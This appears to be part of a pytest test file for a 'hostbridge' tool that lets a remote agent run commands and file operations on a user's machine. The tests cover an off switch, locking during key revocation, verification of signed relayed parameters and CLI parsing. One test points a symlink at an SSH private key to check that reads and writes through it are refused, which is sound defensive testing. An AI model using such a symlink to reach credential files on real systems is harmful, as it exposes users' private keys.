        hostbridge.run_command(home, {"command": "touch ran"}, user_home, hostgate.OffWatch(home, hub_on))
    assert refused.value.reason == hostgate.OFF
    time.sleep(0.5)
    assert not (user_home / "ran").exists()
    assert hostgate.is_off(home)


def test_the_client_and_its_twin_never_handle_a_revocation_at_once(monkeypatch: pytest.MonkeyPatch) -> None:
    """Review 1 pass 3 of #998 at 97f2787: the account's client (the answer, the poll) and the off watch's twin learn
    of a revoked key at the same moment in two threads; `on_revoked` (deleting the state and keys and journaling it,
    `Home.revoked_state`) runs under the lock the two share - one after the other, never at once. Each refusal runs it
    (twice here; the real `revoked_state` then finds the agent gone the second time and does nothing). Fails when the
    twin gets a lock of its own or the lock is not taken."""
    guard = threading.Lock()
    running = [0]
    most = [0]
    runs: list[int] = []

    def on_revoked() -> None:
        with guard:
            running[0] += 1
            most[0] = max(most[0], running[0])
        time.sleep(0.2)
        with guard:
            running[0] -= 1
            runs.append(threading.get_ident())

    client = AgentClient(
        "http://127.0.0.1:9", str(uuid.uuid4()), agent_crypto.new_agent(), bytes(32), on_revoked=on_revoked
    )
    twin = client.twin()

    async def revoked(method: str, path: str, body: object) -> Json:
        raise HubRefusal(401, "key_revoked")

    for each in (client, twin):
        monkeypatch.setattr(each._client, "request", revoked)
    start = threading.Barrier(2)
    errors: list[str] = []

    def ask(each: AgentClient) -> None:
        start.wait(5)
        try:
            each.call("GET", "/v1/me/host")
        except PlatformError as error:
            errors.append(error.code)

    threads = [threading.Thread(target=ask, args=(each,)) for each in (client, twin)]
    try:
        for thread in threads:
            thread.start()
        for thread in threads:
            thread.join(10)
    finally:
        client.close()
        twin.close()
    assert errors == ["agent_revoked", "agent_revoked"]
    assert len(runs) == 2  # each refusal ran it ...
    assert len(set(runs)) == 2  # ... once in each thread
    assert most[0] == 1  # ... and never two at once


def test_a_link_to_a_file_inside_a_store_is_refused(user_home: Path, home: Home) -> None:
    """Defect 3 (rule 3): a link to a file inside a store - `~/notes.txt` -> `~/.ssh/id_ed25519` - is refused for a
    read and a write: only the resolved path names the store (by name the link is an ordinary file of the home, and
    by identity it is the key file itself, not the store directory)."""
    (user_home / ".ssh").mkdir()
    key = user_home / ".ssh" / "id_ed25519"
    key.write_text("secret")
    (user_home / "notes.txt").symlink_to(key)
    for params in (
        {"action": "read", "path": "~/notes.txt"},
        {"action": "write", "path": "~/notes.txt", "content": "overwritten"},
    ):
        with pytest.raises(Refusal) as refused:
            hostbridge.file_operation(params, user_home, home.path)
        assert refused.value.reason == "refused_tool", params
    assert key.read_text() == "secret"


# --- the parameters the hub relays (owner decision of 2026-12-12) ---------------------------------------------------


class Log:
    """The organization's verified log as `relayed` reads it: its head, its principals now and at an `lh`."""

    def __init__(self, seq: int, now: dict[str, Any], then: dict[str, Any]) -> None:
        self.head = SimpleNamespace(seq=seq)
        self.state = SimpleNamespace(principals=now)
        self.then = then

    def state_at(self, lh: int) -> Any:
        return SimpleNamespace(principals=self.then)


class KeyedAccount:
    """An account with the organization's log and the workgroup keys (`org_log`, `keys`, `forget`)."""

    def __init__(self, log: Log, keys: dict[Any, bytes], later: Log | None = None) -> None:
        self.log, self.later, self.ring, self.forgotten = log, later, keys, 0

    def org_log(self, org: str) -> Log:
        return self.later if self.forgotten and self.later is not None else self.log

    def keys(self, org: str) -> dict[Any, bytes]:
        return self.ring

    def forget(self, org: str) -> None:
        self.forgotten += 1


def sealed_params(key: bytes, signer: Ed25519PrivateKey, body: Any, **header: Any) -> Json:
    fields = {
        "id": uuid7(),
        "org": ORG,
        "scope": "wg",
        "scope_id": WG,
        "epoch": 1,
        "author": DEVICE,
        "kind": hostbridge.PARAMS_KIND,
        "ts": SIGNED,
        "lh": 3,
        "wg": WG,
        "task": TASK,
        "session": SESSION,
        "ref": OP,
        **header,
    }
    fields = {name: value for name, value in fields.items() if value is not None}
    return event_format.seal_event(key, event_format.new_header(**fields), body_json(body), signer)


def test_the_relayed_parameters_open_only_as_the_session_devices(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.undo()  # the real `relayed`, not the module's stand-in
    signer = Ed25519PrivateKey.generate()
    public = b64u_encode(signer.public_key().public_bytes(Encoding.Raw, PublicFormat.Raw))
    device = SimpleNamespace(sig=public)
    key = os.urandom(32)
    body = {"operation_id": OP, "type": "host.exec", "params": {"command": "cat > a <<EOF\nx\nEOF"}}
    log = Log(3, {DEVICE: device}, {DEVICE: device})
    account: Any = KeyedAccount(log, {("wg", WG, 1): key})
    good = sealed_params(key, signer, body)
    assert hostbridge.relayed(account, {**REQUEST, "params": good}) == body["params"]
    # signed after the log this computer holds: read again, then known
    ahead = sealed_params(key, signer, body, lh=4)
    later: Any = KeyedAccount(log, {("wg", WG, 1): key}, Log(4, {DEVICE: device}, {DEVICE: device}))
    assert hostbridge.relayed(later, {**REQUEST, "params": ahead}) == body["params"]
    assert later.forgotten == 1
    stranger = Ed25519PrivateKey.generate()
    refused = [
        None,
        {"header": "x"},
        sealed_params(key, signer, body, kind="host.answer"),
        sealed_params(key, signer, body, ref=uuid7()),
        sealed_params(key, signer, body, author=uuid7()),
        sealed_params(key, signer, body, epoch=2),  # no key of that epoch
        ahead,  # still ahead after reading the log again
        sealed_params(key, stranger, body),  # not the device's signature
        sealed_params(os.urandom(32), signer, body),  # another workgroup key
        sealed_params(key, signer, ["not", "an", "object"]),
        sealed_params(key, signer, {**body, "operation_id": uuid7()}),
        sealed_params(key, signer, {**body, "type": "host.file"}),
        sealed_params(key, signer, {**body, "params": "ls"}),
    ]
    for envelope in refused:
        with pytest.raises(Refusal) as found:
            hostbridge.relayed(account, {**REQUEST, "params": envelope})
        assert found.value.reason == "unverified"
    gone: Any = KeyedAccount(Log(3, {}, {DEVICE: device}), {("wg", WG, 1): key})  # removed from the organization since
    with pytest.raises(Refusal):
        hostbridge.relayed(gone, {**REQUEST, "params": good})

    class Unreachable(KeyedAccount):
        def org_log(self, org: str) -> Log:
            raise PlatformError("hub_unreachable")

    with pytest.raises(Refusal) as found:
        hostbridge.relayed(cast(Any, Unreachable(log, {})), {**REQUEST, "params": good})
    assert found.value.reason == "hub_error"


def test_the_bridge_polls_as_one_that_takes_the_relayed_parameters(home: Home) -> None:
    account: Any = FakeAccount(home, {("PUT", "/v1/me/host"): view(), ("POST", "/v1/me/host/poll"): view(False)})
    hostbridge.serve(account, {}, once=True)
    assert ("POST", "/v1/me/host/poll", {"relay": True}) in account.calls


def test_the_host_commands_are_registered() -> None:
    """The `host` commands of the agent tool and their arguments (`hostbridge.register`), without a hub."""
    parser = cli.build_parser()
    allowed = parser.parse_args(["host", "allow", "--task", TASK, "--category", "browser", "--minutes", "5"])
    assert (allowed.task, allowed.category, allowed.minutes) == (TASK, "browser", 5)
    assert parser.parse_args(["host", "on", "--once", "--respect-off"]).respect_off is True
    assert parser.parse_args(["host", "release", "--wg", TASK, "--off"]).off is True
    assert parser.parse_args(["host", "confirm", "off"]).state == "off"
    assert parser.parse_args(["host", "revoke"]).task is None
    for argv in (["host", "off"], ["host", "status"]):
        assert parser.parse_args(argv).command == "host"
